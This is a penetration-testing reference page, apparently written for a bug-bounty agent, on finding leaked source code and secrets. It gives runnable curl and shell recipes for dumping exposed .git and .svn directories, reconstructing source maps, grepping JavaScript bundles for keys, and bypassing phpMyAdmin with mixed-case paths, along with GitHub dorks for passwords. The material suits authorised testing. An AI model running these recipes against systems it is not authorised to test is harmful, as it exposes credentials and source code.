# Source Code & Build Artifact Leakage — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting. Run this class at the START of every recon session —
> findings here routinely unlock the entire attack surface.

## Attacker Model

Build pipelines and ops hygiene leak source, secrets, and API topology through five independent
channels: JS source maps, `.git`/`.svn` directory exposure, Swagger/OpenAPI discovery, dotfiles
(`.env`, `wp-config.php.swp`), and case-sensitivity/path quirks on admin tooling (phpMyAdmin).
Any one of these can hand over hardcoded credentials, internal hostnames, or the full REST
surface without a single authenticated request.

## Testing Checklist

1. Quick-win sweep (run first, <30s): `/.env`, `/.env.production`, `/.env.local`, `/.git/HEAD`,
   `/swagger.json`, `/api/swagger.json`, `/v1/swagger.json`, `/openapi.json`, `/api/openapi.json`,
   `/api-docs`.
2. Source map discovery — derive the CURRENT build hash live (bundle filenames are content-hashed
   and rotate every deploy); a `.map` 404 at an old URL is NOT remediation, it's a new build.
3. `.git`/`.svn` directory exposure — if `/.git/HEAD` returns `ref:`, dump with `git-dumper`; if
   `/.svn/` or `/.svn/wc.db` is reachable, dump with `svn-extractor`.
4. Swagger/OpenAPI full path sweep (see Technique Library) — extract every endpoint, including
   undocumented admin routes not in the UI.
5. Dotfile / case-sensitivity probes on known admin panels (phpMyAdmin, wp-config.php).
6. webpack chunk analysis — grep decoded chunks for `api_key|apiKey|secret|password|token`, base64
   blobs that decode to secrets, and internal hostnames (`internal`, `localhost`, `10.`, `172.`,
   `192.168.`).
7. `.DS_Store` enumeration on macOS-deployed servers — reveals directory structure even without
   directory listing.
8. GitHub org-level recon dorking for leaked secrets referencing the target domain.

## Technique / Payload Library

**Phase 1 quick-win paths** (curl each, flag any 200):
```
/.env /.env.production /.env.local /.git/HEAD
/swagger.json /api/swagger.json /v1/swagger.json /v2/swagger.json /v3/swagger.json
/openapi.json /api/openapi.json /api-docs /api-docs.json
/rest/swagger.json /rest/api-docs /.well-known/openapi.json /graphql/schema.json
```

**Debug / build-artifact paths:**
```
/build-info.json /build/build-info.json /info /actuator/info /api/info
/version /api/version /_version /health /status /ping
/robots.txt /security.txt /.well-known/security.txt /sitemap.xml /manifest.json
/crossdomain.xml /clientaccesspolicy.xml /phpinfo.php /info.php /test.php
/server-status /server-info /.htaccess /web.config /applicationHost.config
/WEB-INF/web.xml /META-INF/MANIFEST.MF /package.json /composer.json /Gemfile
/Dockerfile /docker-compose.yml /.dockerenv
```

**Source map reconstruction:**
```bash
HASH=$(curl -s "https://$TARGET/" | grep -oE 'main\.[a-f0-9]+\.js' | head -1)
curl -s -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "https://$TARGET/static/js/${HASH}.map"
# Next.js: BUILD_ID=$(curl -s https://$TARGET/ | grep -oP '"buildId":"\K[^"]+')
#          curl -s "https://$TARGET/_next/static/$BUILD_ID/_buildManifest.js"
# Extract sources from a .map: python3 json.load() -> sourcesContent[] -> write to disk -> grep for secrets
```
Tool: https://github.com/rarecoil/unwebpack-sourcemap — recovers original source from `.js.map`
files in bulk; cited in a real $25k-class bounty write-up.

**`.git` exposure:**
```bash
curl -s "https://$TARGET/.git/HEAD" | grep -q "ref:" && echo "exposed"
pip3 install git-dumper && git-dumper "https://$TARGET/.git/" /tmp/dumped-repo/
cd /tmp/dumped-repo && trufflehog git file:///tmp/dumped-repo/ | head -50
```

**`.svn` exposure (two independent disclosure paths):**
```bash
# Path A: directory listing
./dirsearch.py -u target -e php,html,js,xml -x 500,403   # finds /.svn/
git clone https://github.com/anantshri/svn-extractor
./svn-extractor.py --url http://url.com --match database.php

# Path B: wc.db file disclosure (works even when /.svn/ listing is blocked)
curl -s https://target.com/.svn/wc.db -o wc.db   # then use svn-extractor to dump all source
```

**wp-config.php backup-extension disclosure:**
```
target.com/wp-config.php          -> 404
target.com/wp-config.php.swp      -> 200, downloads vim swap file (may be hex-encoded, decode it)
target.com/wp-config.php.…        -> 200, downloads via trailing-dots quirk on some stacks
```

**phpMyAdmin case-sensitivity bypass** (Linux case-sensitive routing vs. a case-insensitive
front-end rule):
```
target.com/phpmyadmin/setup/index.php   -> 301 redirect to login (blocked)
target.com/phpMyAdmin/setup/index.php   -> 200 direct access to setup (bypass)
PHPmyadmin / PHPMYadmin / PHPMYADMIN / phpMYadmin / phpmyAdmin -> all 200
```
Same case-toggle idea generalizes to any path-based access-control rule implemented as an
exact-string match — always retry a blocked admin/debug path with mixed case.

**webpack chunk / secret grep:**
```bash
curl -s https://$TARGET/ | grep -oP '"[^"]*\.chunk\.js"' | tr -d '"' | while read chunk; do
  curl -s "https://$TARGET$chunk" | grep -oE '"(api_key|apiKey|secret|password|token|key)"\s*:\s*"[^"]+"'
done
curl -s "https://$TARGET/static/js/main.*.js" | grep -oP '"[A-Za-z0-9+/]{30,}={0,2}"' | while read b64; do
  echo "$b64" | tr -d '"' | base64 -d 2>/dev/null | grep -iE "key|secret|password|token"
done
```

**GitHub recon dorks (org-level secret/source leaks):**
```
org:company extension:csv admin                         (CSV leaks: cc number, cvv, email, phone)
"org:target" pwd/pass/passwd/password
"target. atlassian" pwd/pass/passwd/password
"target. okta" pwd/pass/passwd/password
"Jira. target" pwd/pass/passwd/password
```
Real shape: dev portal behind Basic Auth → GitHub search for `"domain" docker` finds a user's
`docker pull` command with `username:password` embedded → base64-decode the Basic Auth header →
full prod access.

**`.DS_Store` enumeration:**
```bash
curl -s "https://$TARGET/.DS_Store" | xxd | head -10
pip3 install ds_store   # parse to extract filenames
# or https://github.com/lijiejie/ds_store_exp for recursive enumeration
```

## Known False-Positive Patterns

- A `.map` URL that 404s on re-verification is NOT remediation — bundle filenames are
  content-hashed and rotate on every deploy; re-derive the hash live before declaring fixed.
- robots.txt / security.txt alone, with nothing sensitive in them, is Informational only.
- An exposed Swagger doc that only documents already-public endpoints is low-value — the finding
  is the *undocumented/internal* routes it reveals, not the doc's existence.

## Evidence Requirements

- For `.env`/`.git`/`.svn`: the raw HTTP response showing the file/ref content, plus (if secrets
  are present) a redacted screenshot of the specific credential fields found — never paste live
  secrets into a report body.
- For source maps: the reconstructed source file path(s) and the specific secret/endpoint found,
  with the exact `.map` URL and current build hash at time of testing.
- Chain table: source map w/ API key → High/Critical; source map w/ auth logic → Critical;
  Swagger → internal admin routes → High; `.git` exposed → Critical; `build-info` w/ git hash →
  High (CVE targeting); `.env` w/ DB password → Critical.

## Related Writeups

- `writeups/processed/remote-code-execution-rce-ebay-source-code-leak.md` — eBay source code
  leak chained to RCE (index #621, devanshbatham-awesome-bugbounty-writeups corpus).

## Sources

skills2 `hunt-source-leak/SKILL.md`; raw tips corpus (phpMyAdmin case bypass, SVN wc.db, wp-config
backup extension, GitHub dorks, unwebpack-sourcemap); writeups/index.md #621.
